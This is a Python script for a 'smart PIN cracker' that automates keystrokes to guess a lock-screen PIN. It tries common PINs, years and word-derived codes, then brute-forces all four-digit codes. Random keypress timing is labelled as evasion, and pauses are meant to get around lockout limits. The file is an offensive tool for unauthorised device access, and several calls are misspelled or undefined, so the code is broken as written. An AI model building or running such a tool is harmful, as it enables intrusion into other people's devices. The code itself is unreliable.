import time
import keyboard
import pyautogui
from datetime import datetime
import random

class SmartPinCracker:
    def __init__(self):
        self.pin_length = 4

        self.common_pins = [
            '1234', '0000', '1111', '2580', '0852',
            '5555', '4567', '9876', '4321', '12345',

            '1478', '2580', '3690', '1590',
        ]

        self.evasion_level = 3 # 1-5 (The higher, the stealthier it gets)

    def generate_dynamic_common_pins(self):
        dynamic_pins = []

        for year in range(1950, 2020):
            dynamic_pins.append(str(year))

        word_to_num = {
            'love': '5683', 'home': '4663',
            'pass': '7277', 'king': '5464',
            'star': '7827', 'cool': '2665'
        }

        dynamic_pins.extend(word_to_num.values())

        for digit in range(10):
            dynamic_pins.extend(str(digit) *4)

            if digit < 9:
                dynamic_pins.append(str(digit) * 3 + str(digit + 1))

        return  dynamic_pins

    def smart_attack(self):
        print("===SMART PIN CRACKER===")

        print("**TESTING COMMON PINS....\n**")

        common_pins = self.generate_dynamic_common_pins()

        for pin in common_pins[:200]:
            if self.attempt_pin_with_evasion(pin):
                return  pin

        print("**TESTING PIN PATTERNS....\n**")

        patterns = self.generate_pattern_pins()
        for pin in patterns:
            if self.attempt_pin_with_evation(pin):
                return pin


        print("**BRUTE ATTACKING ....\n**")
        return self.brute_force_resilient()


    def attempt_pin_with_evasion(self, pin):

        time.sleep(random.uniform(0.1, 0.5))

        for digit in pin:
            press_delay = random.uniform(0.08, 0.25)

            keyboard.press(digit)
            time.sleep(press_delay)
            keyboard.release(digit)

            if random.random() < 0.1:
                time.sleep(random.uniform(0.2, 0.8))

        time.sleep(random.uniform(0.1, 0.3))
        keyboard.press('enter')
        time.sleep(random.uniform(0.05, 0.15))
        keyboard.release('enter')

        time.sleep(0.5)
        return  self.check_unlock_status()

    def check_unlock_status(self):

        screenshot = pyautogui.screenshot()

        check_points = [(100, 100), (200, 200), (300, 300)]
        locked_count = 0

        for x,y in check_points:
            color = pyautogui.getpixe((x,y))

            if self.is_lock_screen_color(color):
                return locked_count + 1

        return locked_count < 2

    def is_lock_screen_color(self,color):
        avg_color = sum(color) / 3
        return avg_color < 50

    def brute_force_resilient(self):
        max_failures_before_pause = 5
        failures = 0
        pause_duration = 60  # 1 minute pause

        for pin in range(10000):
            pin_str = str(pin).zfill(4)

            if self.attempt_pin_with_evasion(pin_str):
                return pin_str

            failures += 1

            if failures >= max_failures_before_pause:
                print(f"Pausing for {pause_duration} seconds ...")
                time.sleep(pause_duration)
                failures =0

        return None